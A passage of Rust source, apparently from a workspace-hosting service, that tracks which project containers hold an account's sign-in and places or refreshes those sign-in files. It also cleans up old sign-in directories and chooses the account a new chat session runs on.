        let mut m = self.handed_read()?;
        if f(&mut m) { self.store.put_kv(HANDED_KEY, &json!(m))?; }
        Ok(())
    }

    /// The map of handed accounts, after the running workspaces not seeded yet have been (`handed_seed_running`). A map
    /// that cannot be read is unknown, and unknown is "handed nowhere": no copy of a sign-in is taken back and no limit
    /// report naming an account is believed until it can be read again.
    pub async fn accounts_handed(&self) -> Handed {
        self.handed_seed_running().await;
        self.handed_read().unwrap_or_else(|e| {
            if crate::agentd::now_and_then("handed-read", std::time::Duration::from_secs(600)) { tracing::warn!("accounts: {e:#} — until it is fixed, the accounts count as given to nobody"); }
            Handed::new()
        })
    }

    /// The projects account `id` has been handed to.
    pub async fn account_handed_to(&self, id: &str) -> Vec<String> {
        self.accounts_handed().await.remove(id).unwrap_or_default()
    }

    /// The projects seeded so far; called under `handed_lock`. Where only the flag of the one-time seed is there, the
    /// projects in the map now are the seeded ones — written down at once, so that a project the map gains later is not
    /// taken for seeded. A value that cannot be read is an error, never "nothing seeded".
    fn handed_seeded_load(&self) -> Result<HashSet<String>> {
        if let Some(v) = self.store.get_kv(HANDED_SEEDED_PROJECTS_KEY)? { return Ok(serde_json::from_value(v)?) }
        if self.store.get_kv(HANDED_SEEDED_KEY)?.and_then(|v| v.as_bool()) != Some(true) { return Ok(HashSet::new()) }
        let seeded: HashSet<String> = self.handed_read()?.into_values().flatten().collect();
        self.handed_seeded_save(&seeded)?;
        Ok(seeded)
    }

    fn handed_seeded_save(&self, seeded: &HashSet<String>) -> Result<()> {
        let mut list: Vec<&String> = seeded.iter().collect();
        list.sort();
        self.store.put_kv(HANDED_SEEDED_PROJECTS_KEY, &json!(list))
    }

    /// The projects whose workspace has been read into the map.
    pub fn handed_seeded(&self) -> Result<HashSet<String>> {
        let _g = handed_lock().lock().unwrap_or_else(|e| e.into_inner());
        self.handed_seeded_load()
    }

    /// The seed of the map, per project, run before every question "where was this account handed": the account directory
    /// of each running workspace whose project is not seeded yet is listed, and a name there that is the id of an
    /// existing account is recorded for that project — once per project, the first time its workspace is seen running.
    /// The seed trusts that first sight on purpose: an older core kept no record of where it handed an account, and a
    /// workspace stopped at the upgrade resumes its conversations by itself and refreshes the sign-ins there; without the
    /// record the refreshed copy would never be taken back, and another project would get the older stored one (a refresh
    /// token used twice can revoke the whole sign-in). Cheap once every running project is seeded: the project list, and
    /// one instance list while a stopped project is not. A listing that fails does not seed its project (it is read
    /// again, no sooner than `HANDED_SEED_RETRY`); one is waited for at most `HANDED_SEED_WAIT`.
    pub(crate) async fn handed_seed_running(&self) {
        let pending = |s: &Self| -> Option<Vec<String>> {
            let seeded = s.handed_seeded().map_err(|e| tracing::warn!("accounts: the list of the workspaces that were read was not read: {e:#}")).ok()?;
            let projects = s.store.list_projects().ok()?;
            Some(projects.into_iter().map(|p| p.name).filter(|p| !seeded.contains(p)).collect())
        };
        if pending(self).is_none_or(|p| p.is_empty()) { return }
        let _g = handed_seed_lock().lock().await;
        let Some(pending) = pending(self).filter(|p| !p.is_empty()) else { return };
        let Ok(instances) = self.incus.instances().await else { return };
        let running: HashSet<String> = instances.into_iter().filter(|i| i.status == "Running").map(|i| i.name).collect();
        let mut reads = Vec::new();
        for p in pending {
            // the instance name ends with the project's (`ws-<owner>-<project>`): no question to Coder for a stopped one
            if !running.iter().any(|r| r.ends_with(&format!("-{p}"))) { continue }
            let inst = self.workspace_instance(&p).await;
            if !running.contains(&inst) { continue }
            let key = (self.cfg.state_dir.clone(), p.clone());
            {
                let mut tries = handed_seed_tries().lock().unwrap_or_else(|e| e.into_inner());
                match tries.get(&key) {
                    Some(SeedTry::Running) => continue,
                    Some(SeedTry::Failed(at)) if at.elapsed() < HANDED_SEED_RETRY => continue,
                    _ => { tries.insert(key.clone(), SeedTry::Running); }
                }
            }
            // in a task of its own: a reading that outlasts the wait is not dropped half-way (Incus cleans up after it)
            let s = self.clone();
            reads.push(tokio::spawn(async move {
                let ok = s.handed_seed_one(&p, &inst).await;
                let mut tries = handed_seed_tries().lock().unwrap_or_else(|e| e.into_inner());
                if ok { tries.remove(&key); } else { tries.insert(key, SeedTry::Failed(std::time::Instant::now())); }
            }));
        }
        let _ = tokio::time::timeout(HANDED_SEED_WAIT, futures_util::future::join_all(reads)).await;
    }

    /// The first reading of `project`'s workspace `inst` into the map; false when it failed.
    async fn handed_seed_one(&self, project: &str, inst: &str) -> bool {
        let Ok(Some(made)) = self.store.get_project(project).map(|p| p.map(|p| p.created_at)) else { return false };
        // no account directory (none was ever placed there) is an empty listing, not a failure
        let listing = match self.incus.exec(inst, &["sh", "-c", &format!("cd {WS_DIR} 2>/dev/null || exit 0; ls -1A")]).await {
            Ok(l) => l,
            Err(e) => { tracing::warn!("accounts: the directory of accounts in {inst} was not read — project {project} will be read later: {e:#}"); return false }
        };
        let Ok(accounts) = self.accounts() else { return false };
        let ids: HashSet<String> = accounts.into_iter().map(|a| a.id).collect();
        let found = handed_seen(&listing, &ids);
        let written = (|| -> Result<bool> {
            let _g = handed_lock().lock().unwrap_or_else(|e| e.into_inner());
            // a project deleted meanwhile stays forgotten (`handed_forget_project` runs after the project is gone), and one
            // made again under its name is not credited with what the old workspace listed
            if self.store.get_project(project)?.map(|p| p.created_at) != Some(made.clone()) { return Ok(false) }
            let mut m = self.handed_read()?;
            if found.iter().fold(false, |ch, id| handed_add(&mut m, id, project) || ch) { self.store.put_kv(HANDED_KEY, &json!(m))?; }
            let mut seeded = self.handed_seeded_load()?;
            if seeded.insert(project.to_string()) { self.handed_seeded_save(&seeded)?; }
            Ok(true)
        })();
        match written {
            Ok(true) if !found.is_empty() => {
                let text = found.join(", ");
                tracing::info!("accounts: at the first reading of the workspace {inst} sign-ins were found: {text} — recorded as given to project {project}");
                let _ = self.store.event("account", project, &t!("at the first reading of the workspace sign-ins were found: {text} — recorded as given to this project"));
                true
            }
            Ok(_) => true,
            Err(e) => { tracing::warn!("accounts: the map of what was given out was not written: {e:#}"); false }
        }
    }

    /// Keep `old`, the copy of account file `name` being replaced in `scope`, as the latest of the `PREV_COPIES` replaced
    /// ones: the older ones move a place down, the oldest goes.
    pub(crate) fn keep_replaced(&self, scope: &str, name: &str, old: &str) -> Result<()> {
        for n in (2..=PREV_COPIES).rev() {
            if let Some(v) = self.store.get_secret(scope, &prev_key(name, n - 1))? { self.store.put_secret(scope, &prev_key(name, n), &v)?; }
        }
        self.store.put_secret(scope, &prev_key(name, 1), old)
    }

    /// A deleted project leaves the map and the seeded projects: a project made again under the same name starts clean.
    pub fn handed_forget_project(&self, project: &str) -> Result<()> {
        let _g = handed_lock().lock().unwrap_or_else(|e| e.into_inner());
        let mut m = self.handed_read()?;
        if handed_drop_project(&mut m, project) { self.store.put_kv(HANDED_KEY, &json!(m))?; }
        let mut seeded = self.handed_seeded_load()?;
        if seeded.remove(project) { self.handed_seeded_save(&seeded)?; }
        Ok(())
    }

    #[cfg(test)]
    pub(crate) fn handed_seed_retry_now(&self) {
        handed_seed_tries().lock().unwrap().retain(|(dir, _), _| dir != &self.cfg.state_dir);
    }

    /// Materialize the account in the project workspace and return the environment for the
    /// session start.
    pub async fn account_session_env(&self, project: &str, id: &str) -> Result<(HashMap<String, String>, Vec<String>)> {
        let a = self.account(id)?;
        // a sign-in the core refreshes (Claude, Codex) is read for a hand-out under its refresh lock: a refresh under way
        // finishes first and the workspace gets its rotated file. The hand-out is recorded before that, so a refresh that comes
        // later sees it; and nobody waits for the workspace itself (signins.rs `signin_given`)
        let grant = crate::limits::Grant::of(&a.provider);
        let refreshed_here = grant.is_some();
        // recorded before anything else: from here on this project's workspace holds the account
        self.handed_seed_running().await;
        self.handed_change(|m| handed_add(m, id, project))?;
        // the living copy goes into the store first, while nobody waits for this start (signins.rs)
        if refreshed_here && !a.files.is_empty() { self.signin_ready(id, &self.workspace_instance(project).await).await; }
        let scope = format!("account:{id}");
        let mut env = HashMap::new();
        for k in &a.env_keys {
            if let Some(v) = self.store.get_secret(&scope, k)? { env.insert(k.clone(), v); }
        }
        if !a.files.is_empty() {
            let inst = self.workspace_instance(project).await;
            let dir = format!("{WS_DIR}/{}", a.id);
            if a.provider == "antigravity" {
                // the agy home directory archive — first the fresher copy from running workspaces, then the unpack and the
                // shared ~/.gemini/config as a symlink (rules, MCP, skills — one set per workspace)
                let a = self.freshest_agy_home(&a).await;
                let tgz = self.store.get_secret(&scope, "file:home.tgz")?.ok_or_else(|| anyhow!(said!("account {} has no archive home.tgz", a.id)))?;
                let bytes = b64std_decode(tgz.trim()).ok_or_else(|| anyhow!(said!("archive of account {}: not base64", a.id)))?;
                // Archives stored before the allow-list carry the whole `.gemini` of some workspace — every push is
                // cleaned, not only what is pulled from now on
                let bytes = if agy_filter_on() {
                    let (stored, cleaned) = agy_clean_archive_blocking(bytes).await.map_err(|e| anyhow!(said!("archive of account {}: {e:#}", a.id)))?;
                    // the cleaned archive goes back into the store once, in place of the old one (not kept as a replaced
                    // copy: the point is that the store no longer holds the executables), and later pushes are cheap
                    // (unless a fresher copy was taken in meanwhile)
                    if cleaned != stored && self.store.get_secret(&scope, "file:home.tgz")?.as_deref() == Some(tgz.as_str()) {
                        self.store.put_secret(&scope, "file:home.tgz", &b64std(&cleaned))?;
                        tracing::info!("account {}: the Antigravity archive in the storage was cleaned: {} KiB → {} KiB", a.id, stored.len() >> 10, cleaned.len() >> 10);
                        let _ = self.store.event("account", &a.id, &t!("the archive of the Antigravity sign-in “{}” in the storage was cleaned: only the sign-in files were left", a.label));
                    }
                    cleaned
                } else { bytes };
                self.incus.file_push(&inst, &format!("{dir}/home.tgz"), &bytes, 0o600).await?;
                self.incus.exec(&inst, &["sh", "-c", &format!("mkdir -p {dir} && tar -xzf {dir}/home.tgz -C {dir} --no-same-owner --no-same-permissions && rm -f {dir}/home.tgz && mkdir -p {dir}/.gemini /home/coder/.gemini/config && ln -sfn /home/coder/.gemini/config {dir}/.gemini/config && chown -R 1000:1000 {WS_DIR} && chmod 700 {WS_DIR} {dir}")]).await?;
                return Ok(session_env(&a, &env));
            }
            // only the provider's token file of a Claude or Codex sign-in goes into a workspace: the engine's config
            // there is the adapter's to write; a file of another name stored before stays in the store, unsent
            let (send, kept): (Vec<&String>, Vec<&String>) = a.files.iter().partition(|n| !refreshed_here || login_file_of(&a.provider, n));
            if !kept.is_empty() { tracing::info!("account {}: the files {} stay in the storage — only the sign-in file goes to the workspace {project}", a.id, kept.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", ")); }
            for name in send {
                match grant {
                    Some(g) => self.signin_given(&a, g, &inst).await?,
                    None => self.incus.file_push(&inst, &format!("{dir}/{name}"), self.login_stored(&a, name)?.as_bytes(), 0o600).await?,
                }
            }
            self.incus.exec(&inst, &["sh", "-c", &format!("chown -R 1000:1000 {WS_DIR} && chmod 700 {WS_DIR} {dir}")]).await?;
        }
        Ok(session_env(&a, &env))
    }

    /// Names of projects with a running workspace (for a sign-in terminal without an
    /// explicit project)
    pub async fn running_project_names(&self) -> Vec<String> {
        let Ok(instances) = self.incus.instances().await else { return Vec::new() };
        let running: std::collections::HashSet<String> = instances.into_iter().filter(|i| i.status == "Running").map(|i| i.name).collect();
        let mut out = Vec::new();
        for st in self.store.list_projects().unwrap_or_default() { if running.contains(&self.workspace_instance(&st.name).await) { out.push(st.name.clone()); } }
        out
    }

    /// Before a new terminal sign-in of Claude or Codex in `project` (`account_login`): remove the sign-in directories
    /// there older than `LOGIN_DIR_KEEP_SECS` — a fixed listing of `LOGINS_DIR`, the names checked here
    /// (`login_dirs_stale`), then one `rm` of those. Nothing of it fails the sign-in; an owner's server (no workspace) is
    /// left alone.
    pub async fn login_dirs_sweep(&self, project: &str) {
        if self.store.get_host(project).ok().flatten().is_some() { return }
        let inst = self.workspace_instance(project).await;
        let stale = match self.incus.exec(&inst, &["sh", "-c", LOGINS_LIST_CMD]).await {
            Ok(listing) => login_dirs_stale(&listing, now_secs()),
            Err(e) => { tracing::warn!("sign-in in {project}: the directories of former sign-ins were not read: {e:#}"); return }
        };
        if stale.is_empty() { return }
        let mut cmd: Vec<&str> = vec!["rm", "-rf", "--"];
        cmd.extend(stale.iter().map(String::as_str));
        match self.incus.exec(&inst, &cmd).await {
            Ok(_) => tracing::info!("sign-in in {project}: directories of former sign-ins deleted: {}", stale.len()),
            Err(e) => tracing::warn!("sign-in in {project}: the directories of former sign-ins were not deleted: {e:#}"),
        }
    }

    /// Record the sign-in terminal `pty` of directory `dir` in `project` (`account_login`): the import of that directory
    /// reads its exit code and its last lines. Records older than a day are dropped.
    pub fn login_terminal_record(&self, project: &str, dir: &str, pty: &str, provider: &str) -> Result<()> {
        let _g = login_terminals_lock().lock().unwrap_or_else(|e| e.into_inner());
        let mut m = self.store.get_kv(LOGIN_TERMINALS_KEY)?.filter(Value::is_object).unwrap_or_else(|| json!({}));
        let now = now_secs();
        if let Some(o) = m.as_object_mut() {
            o.retain(|_, v| v.get("at").and_then(Value::as_u64).is_some_and(|a| now.saturating_sub(a) < LOGIN_TERMINAL_KEEP_SECS));
            o.insert(dir.to_string(), json!({ "project": project, "pty": pty, "provider": provider, "at": now }));
        }
        self.store.put_kv(LOGIN_TERMINALS_KEY, &m)
    }

    /// What the sign-in terminal of `dir` in `project` left: the terminal recorded for the directory, else `pty` the
    /// page named (a plain id only). None when no terminal is known or the adapter does not answer.
    pub(crate) async fn login_terminal_outcome(&self, project: &str, dir: &str, pty: Option<&str>) -> Option<TermOutcome> {
        let recorded = self.store.get_kv(LOGIN_TERMINALS_KEY).ok().flatten().and_then(|m| m.get(dir).cloned())
            .filter(|r| r.get("project").and_then(Value::as_str) == Some(project))
            .and_then(|r| r.get("pty").and_then(Value::as_str).map(str::to_string));
        let id = recorded.or_else(|| pty.map(str::to_string)).filter(|p| crate::agentd::plain_id(p))?;
        let client = self.agentd_client(project).await.ok()?;
        let info = client.pty(&id).await.ok()?;
        let exit_code = info.get("exit_code").and_then(Value::as_i64).and_then(|c| i32::try_from(c).ok());
        let text = client.get(&format!("/v1/ptys/{id}/text")).await.ok().and_then(|v| v.get("text").and_then(Value::as_str).map(str::to_string)).unwrap_or_default();
        Some(TermOutcome { exit_code, text })
    }

    /// Antigravity sign-in watcher: every 6 s checks `agy models` under the sign-in directory; signed in — the account is
    /// imported, the sign-in terminal is killed, the sign-in directory removed; the terminal was closed by the user —
    /// cancel; 20 minutes — timeout.
    pub async fn agy_login_watch(&self, project: String, dir: String, pty: String) {
        let key = format!("accounts.agylogin.{pty}");
        let put = |st: Value| { let _ = self.store.put_kv(&key, &st); };
        put(json!({ "status": "waiting", "project": project, "dir": dir, "pty": pty, "started": now_secs() }));
        let inst = self.workspace_instance(&project).await;
        let client = self.agentd_client(&project).await.ok();
        for _ in 0..200 {
            tokio::time::sleep(std::time::Duration::from_secs(6)).await;
            if let Some(c) = &client {
                match c.get(&format!("/v1/ptys/{pty}")).await {
                    Ok(v) if v.get("alive").and_then(|a| a.as_bool()) == Some(false) => { put(json!({ "status": "cancelled", "project": project, "dir": dir, "pty": pty })); let _ = self.incus.exec(&inst, &["rm", "-rf", &dir]).await; return; }
                    Err(_) => { put(json!({ "status": "cancelled", "project": project, "dir": dir, "pty": pty })); let _ = self.incus.exec(&inst, &["rm", "-rf", &dir]).await; return; }
                    _ => {}
                }
            }
            if self.agy_signed_in(&inst, &dir).await.is_none() { continue }
            match self.account_import(AccountImport { provider: "antigravity".into(), project: project.clone(), label: None, dir: Some(dir.clone()), pty: None }).await {
                Ok(a) => {
                    put(json!({ "status": "done", "project": project, "dir": dir, "pty": pty, "account": a.id, "label": a.label, "models": a.models.len() }));
                    let _ = self.store.event("account", &a.id, &t!("the Antigravity sign-in “{}” was imported from {project}", a.label));
                    if let Some(c) = &client { let _ = c.delete(&format!("/v1/ptys/{pty}")).await; }
                    let _ = self.incus.exec(&inst, &["rm", "-rf", &dir]).await;
                }
                Err(e) => { tracing::warn!("Antigravity sign-in in {project}: {e:#}"); put(json!({ "status": "error", "project": project, "dir": dir, "pty": pty, "error": format!("{e:#}") })); }
            }
            return;
        }
        put(json!({ "status": "timeout", "project": project, "dir": dir, "pty": pty }));
        if let Some(c) = &client { let _ = c.delete(&format!("/v1/ptys/{pty}")).await; }
        let _ = self.incus.exec(&inst, &["rm", "-rf", &dir]).await;
    }

    /// Antigravity: is agy signed in under home directory `home` in the workspace (`agy models` answers "Please sign in" without a
    /// sign-in). Returns the list of native models if signed in.
    pub async fn agy_signed_in(&self, inst: &str, home: &str) -> Option<Vec<String>> {
        let out = self.incus.exec(inst, &["su", "-", "coder", "-c", &format!("HOME={home} timeout 60 agy models </dev/null 2>&1")]).await.ok()?;
        // the answer is the workspace's: the ids are kept only within the sane limits
        let models = sane_agy_models(parse_agy_models(&out));
        if models.is_empty() { None } else { Some(models) }
    }

    /// Archive of the agy home directory (base64 tgz) — the files of `AGY_KEEP`, rebuilt by `agy_clean_archive` (with
    /// `CLOUDD_AGY_HOME_FILTER=off` — the whole `.gemini` without logs, caches, conversations and databases), the timestamp
    /// of its files and the native models.
    pub async fn agy_home_pack(&self, inst: &str, home: &str) -> Result<(String, u64, Vec<String>)> {
        let models = self.agy_signed_in(inst, home).await.ok_or_else(|| anyhow!(said!("there is no Antigravity sign-in in {home}: agy models gives no models — sign in with Google in the terminal")))?;
        let tmp = format!("/tmp/agy-home-{}.tgz", now_secs());
        let filter = agy_filter_on();
        let cmd = if filter {
            // only the allowed paths are asked for, a missing one is skipped; what comes back is rebuilt anyway
            let want = AGY_KEEP.iter().map(|p| crate::service::shell_quote(p)).collect::<Vec<_>>().join(" ");
            format!("cd {} && set -- && for f in {want}; do [ -f \"$f\" ] && set -- \"$@\" \"$f\"; done; [ $# -gt 0 ] && tar -czf {tmp} \"$@\" && chmod 600 {tmp}", crate::service::shell_quote(home))
        } else {
            let excl = AGY_EXCLUDES.iter().map(|e| format!("--exclude='{e}'")).collect::<Vec<_>>().join(" ");
            format!("cd {home} && tar {excl} -czf {tmp} .gemini && chmod 600 {tmp}")
        };
        self.incus.exec(inst, &["sh", "-c", &cmd]).await?;
        let pulled = self.incus.file_pull_max(inst, &tmp, crate::incus::PULL_ARCHIVE_MAX).await;
        let _ = self.incus.exec(inst, &["rm", "-f", &tmp]).await;
        let bytes = if filter { agy_clean_archive_blocking(pulled?).await?.1 } else { pulled? };
        let stamp = self.agy_home_stamp(inst, home).await;
        Ok((b64std(&bytes), stamp, models))
    }

    /// Timestamp of the freshest file in the agy store — of `AGY_KEEP` (with the filter off: without logs and databases) —
    /// 0 if the directory is missing or the workspace names a time further ahead than clock skew.
    pub async fn agy_home_stamp(&self, inst: &str, home: &str) -> u64 {
        let cmd = if agy_filter_on() {
            let names = AGY_KEEP.iter().map(|p| crate::service::shell_quote(p.rsplit('/').next().unwrap_or(p))).collect::<Vec<_>>().join(" -o -name ");
            format!("find {}/.gemini/antigravity-cli -maxdepth 1 -type f \\( -name {names} \\) -printf '%T@\\n' 2>/dev/null | sort -n | tail -1", crate::service::shell_quote(home))
        } else {
            format!("find {home}/.gemini/antigravity-cli -maxdepth 1 -type f ! -name '*.db*' ! -name '*.log' ! -name '*.timestamp' -printf '%T@\n' 2>/dev/null | sort -n | tail -1")
        };
        self.incus.exec(inst, &["sh", "-c", &cmd]).await.ok().map(|o| stamp_from_workspace(&o, now_secs())).unwrap_or(0)
    }

    /// Running workspaces of the projects account `id` has been handed to — the only ones a fresher copy of its sign-in
    /// is taken from.
    pub(crate) async fn handed_instances(&self, id: &str) -> Vec<String> {
        let handed = self.account_handed_to(id).await;
        if handed.is_empty() { return Vec::new() }
        let Ok(instances) = self.incus.instances().await else { return Vec::new() };
        let running: HashSet<String> = instances.into_iter().filter(|i| i.status == "Running").map(|i| i.name).collect();
        let mut out = Vec::new();
        for p in &handed { let inst = self.workspace_instance(p).await; if running.contains(&inst) && !out.contains(&inst) { out.push(inst); } }
        out
    }

    /// `handed_instances` for a refresh: a map of handed accounts or a list of instances that cannot be read is an
    /// error, not "none" — the core refreshes a sign-in only when it knows no running workspace holds it.
    pub(crate) async fn handed_instances_known(&self, id: &str) -> Result<Vec<String>> {
        self.handed_seed_running().await;
        let handed = self.handed_read()?.remove(id).unwrap_or_default();
        if handed.is_empty() { return Ok(Vec::new()) }
        let instances = self.incus.instances().await?;
        let running: HashSet<String> = instances.into_iter().filter(|i| i.status == "Running").map(|i| i.name).collect();
        let mut out = Vec::new();
        for p in &handed {
            // (the instance name ends with the project's: no question to Coder for a stopped one)
            if !running.iter().any(|r| r.ends_with(&format!("-{p}"))) { continue }
            let inst = self.workspace_instance(p).await;
            if running.contains(&inst) && !out.contains(&inst) { out.push(inst); }
        }
        Ok(out)
    }

    /// A fresher copy of the agy home directory from a running workspace the account was handed to (tokens are refreshed
    /// inside the container) — into the store, the previous copies kept as `file:home.tgz.prev`, `.prev2`, `.prev3`.
    pub async fn freshest_agy_home(&self, a: &Account) -> Account {
        let mut a = a.clone();
        let dir = format!("{WS_DIR}/{}", a.id);
        for inst in self.handed_instances(&a.id).await {
            let stamp = self.agy_home_stamp(&inst, &dir).await;
            if stamp <= a.stamp { continue }
            match self.agy_home_pack(&inst, &dir).await {
                Ok((tgz, st, models)) => {
                    let scope = format!("account:{}", a.id);
                    if let Ok(Some(old)) = self.store.get_secret(&scope, "file:home.tgz") {
                        if let Some(old) = agy_replaced_copy(old).await { let _ = self.keep_replaced(&scope, "home.tgz", &old); }
                    }
                    if self.store.put_secret(&scope, "file:home.tgz", &tgz).is_ok() {
                        a.stamp = st; if !models.is_empty() { a.models = models; }
                        let (stamp, models) = (a.stamp, a.models.clone());
                        let _ = self.account_change(&a.id, |x| { x.stamp = stamp; x.models = models; true });
                        let _ = self.store.event("account", &a.id, &t!("the Antigravity sign-in “{}” was renewed in {inst} — the fresh copy was taken into the storage", a.label));
                        tracing::info!("account {}: the home directory of agy from {inst} is newer than the copy in the storage — taken", a.id);
                    }
                }
                Err(e) => tracing::warn!("account {}: the fresh copy of agy from {inst}: {e:#}", a.id),
            }
        }
        a
    }

    /// Account sign-in file — the freshest copy: from the store or from the account directory in a running workspace if the
    /// tokens there are newer (Codex and Claude Code refresh them themselves, inside the container, and get a new refresh_token;
    /// the store copy does not know about it, and unpacking the old copy at session start would wipe the new one). The core
    /// takes the fresh copy into the store: only the provider's token file, only from workspaces the account was handed to, only
    /// a copy `judge_login_copy` accepts, only one the provider calls this account's (signins.rs); the replaced copies are kept
    /// as `file:<name>.prev`, `.prev2` and `.prev3` (`keep_replaced`).
    pub async fn freshest_login_file(&self, a: &Account, name: &str) -> Result<String> {
        if login_file_of(&a.provider, name) { self.signin_found(&a.id).await; }
        self.login_stored(a, name)
    }
    pub(crate) fn login_stored(&self, a: &Account, name: &str) -> Result<String> {
        self.store.get_secret(&format!("account:{}", a.id), &format!("file:{name}"))?.ok_or_else(|| anyhow!(said!("account {} has no file {name}", a.id)))
    }

    /// Account for a new session: an explicit one from the request body (`""` — no account), otherwise the project default when it
    /// carries the session's engine (failover.rs `account_fits`); for Codex without one — the freshest ChatGPT subscription if there is
    /// one that no limit blocks: the gate for Codex is needed only for the proxy's OpenAI-compatible models, and the owner who signed in to
    /// ChatGPT expects the Codex chat to go through the subscription (Claude through the gate is left alone: Fable is there). DeepSeek
    /// Harness without one — the newest DeepSeek key if there is one (the owner who added a key expects the harness to run on it),
    /// otherwise the gate.
    ///
    /// A chat brought back (`{resume}`) with no account named goes on where its record says, and the record is read first: the default and
    /// its pool stand in only for a chat that runs on that default. One the owner has taken to another engine or another account — because
    /// the default is out of its limit, as a rule — must not be thrown onto the default's pool by its next start.
    pub async fn resolve_session_account(&self, project: &str, body: &mut Value) -> Result<()> {
        // an owner's server: accounts are not placed there in v0 — the session runs with the server's env.sh (the gate
        // addresses); sign in on the server itself in a terminal if a subscription is wanted
        if self.store.get_host(project)?.is_some() {
            if body.get("account").and_then(|v| v.as_str()).map(|a| !a.is_empty()).unwrap_or(false) { bail!(said!("accounts are not placed on the server {project}: sign in in a terminal on the server itself")); }
            body["account"] = json!("");
            return Ok(());
        }
        let unnamed = !body.get("account").is_some_and(|a| a.is_string());
        let rec = match body.get("resume").and_then(|r| r.as_str()).filter(|id| unnamed && crate::agentd::plain_id(id)) {
            None => None,
            Some(id) => match self.resumed_record(project, id).await {
                Ok(r) => r,
                // what the chat runs on is not known: nothing stands in for it
                Err(e) => { tracing::info!("project {project}: the record of chat {} was not read before resuming — the sign-in stays the one that is in it: {e:#}", crate::agentd::short_id(id)); return Ok(()) }
            },
        };
        self.resolve_account_of(project, body, rec.as_ref()).await
    }

    /// The record of a chat to be brought back as its adapter has it; None — it has none under that id: the engine's own conversation
    /// picked up from the disk, a new record of ours.
    pub(crate) async fn resumed_record(&self, project: &str, id: &str) -> Result<Option<Value>> {
        match self.agentd_client(project).await?.get(&format!("/v1/sessions/{id}")).await {
            Ok(v) => Ok(v.get("info").filter(|i| i.is_object()).cloned()),
            Err(e) if format!("{e:#}").starts_with("agentd: 404") => Ok(None),
            Err(e) => Err(e),
        }
    }

    /// `resolve_session_account` in a workspace, `rec` — the record of the chat a `{resume}` with no account named brings back (None — a new
    /// session, or one with its account named).
    pub(crate) async fn resolve_account_of(&self, project: &str, body: &mut Value, rec: Option<&Value>) -> Result<()> {
        let explicit = body.get("account").and_then(|v| v.as_str()).map(str::to_string);
        let explicit_given = explicit.clone().filter(|s| !s.is_empty());
        let default = if explicit.is_some() { None } else { self.project_account(project)? };
        if let Some(r) = rec {
            // the gate chosen by hand (`""`), an account of its own, no account though the project has a default: the record's word stands.
            // And a chat the owner is taking to another engine (`engine_next`) starts now, if it does, on the engine and the sign-in it has:
            // those of the next one were found with the choice (enginemove.rs)
            let stays = match (r.get("account").and_then(|a| a.as_str()), default.as_deref()) { (Some(on), Some(d)) => on != d, (None, None) => false, _ => true };
            if stays || r.get("engine_next").is_some_and(|n| !n.is_null()) { return Ok(()) }
        }
        // (a conversation brought back with its account named and not its engine: the engine is not known here)
        let engine = body.get("agent").and_then(|a| a.as_str()).or_else(|| rec?.get("agent")?.as_str()).map(str::to_string)
            .or_else(|| (explicit.is_none() || body.get("resume").is_none()).then(|| "claude".to_string()));
        let mut chosen = explicit_given.clone().or(default);
        if let (Some(engine), Some(id)) = (engine.as_deref(), chosen.clone()) {
            match (self.account(&id).map(|a| a.provider), explicit_given.is_some()) {
                // a DeepSeek key is DeepSeek Harness's alone: one named for a conversation of another engine is refused
                (Ok(p), true) if key_of_another_engine(engine, &p) => bail!(said!("account {id} is a DeepSeek key: it fits only chats of DeepSeek Harness")),
                // a project default that is another engine's sign-in (Claude's under a Codex chat) carries nothing for this one: it gets an
                // account of its own below, or the gate (it was so for Antigravity and DeepSeek Harness alone; the others went through the
                // gate under the name of an account they never read)
                (Ok(p), false) if !crate::failover::account_fits(engine, &p) => chosen = None,
                // a default gone from the core does not stop a chat that goes on
                (Err(_), false) if rec.is_some() => return Ok(()),
                _ => {}
            }
        }
        if chosen.is_none() && body.get("account").is_none() {
            let agent = engine.clone();
            let stored_account = rec.and_then(|r| r.get("account")).and_then(|a| a.as_str());
            if matches!(agent.as_deref(), Some("codex") | Some("antigravity") | Some("dsh")) && stored_account.is_none() {
                // Codex — a ChatGPT subscription: the newest account of the provider, otherwise the gate. Antigravity — a Google
                // sign-in: a free pool account, else the newest free one (`agy_default_account`); every one blocked by a limit — the
                // gate, with a note (of both). DeepSeek Harness — the newest DeepSeek key, otherwise the gate
                let prov = agent.clone().unwrap_or_default();
                let list = self.accounts()?;
                chosen = if prov == "antigravity" { agy_default_account(&list, &|id| self.account_blocked_until(id).is_some()).map(|a| a.id) }
                    else if prov == "dsh" { newest_deepseek_key(&list, &|id| self.account_blocked_until(id).is_some()).map(|a| a.id) }
                    else {
                        let newest = |free: bool| list.iter().filter(|a| a.provider == prov && a.kind == "subscription" && !(free && self.account_blocked_until(&a.id).is_some())).max_by(|a, b| a.created_at.cmp(&b.created_at)).map(|a| a.id.clone());
                        match newest(false) {
                            // the newest is out of its limit: every turn there would be refused until the reset — the newest free one
                            // instead. But for one of the pool with a free one beside it: that one stands in below, with its note
                            Some(id) if self.account_blocked_until(&id).is_some() && self.pool_substitute(&id).await.is_none() => newest(true),
                            other => other,
                        }
                    };
                if let Some(id) = &chosen {
                    tracing::info!("project {project}: {prov} without a default account — subscription {id}");
                    // resuming an old session without an account: agentd applies the new environment only with
                    // reassign
                    if body.get("resume").is_some() { body["reassign"] = json!(true); }
                } else if let Some((whose, what)) = match prov.as_str() { "antigravity" => Some(("Antigravity", t!("chat"))), "codex" => Some(("ChatGPT", t!("chat"))), _ => None } {
                    let until = list.iter().filter(|a| a.provider == prov && a.kind == "subscription").filter_map(|a| self.account_blocked_until(&a.id)).min();
                    if let Some(u) = until {
                        let note = t!("the {whose} accounts hit their limit{} — the {what} goes through the project gate", crate::failover::until_text(Some(&rfc3339_utc(u))));
                        tracing::info!("project {project}: {note}");
                        body["note"] = json!(note);
                    }
                }
            }
        }
        let Some(mut id) = chosen else { return Ok(()) };
        // the default account is blocked by a limit → a free one from the pool (an explicitly chosen account is
        // not substituted)
        if explicit_given.is_none() { if let Some((next, note)) = self.pool_substitute(&id).await {
            tracing::info!("project {project}: {note}");
            id = next.id; body["note"] = json!(note);
            if body.get("resume").is_some() { body["reassign"] = json!(true); }
        } }
        let (env, unset) = self.account_session_env(project, &id).await?;
        body["account"] = json!(id);
        body["env"] = json!(env);
        body["unset"] = json!(unset);
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn acc(provider: &str, kind: &str, files: &[&str], env_keys: &[&str]) -> Account {
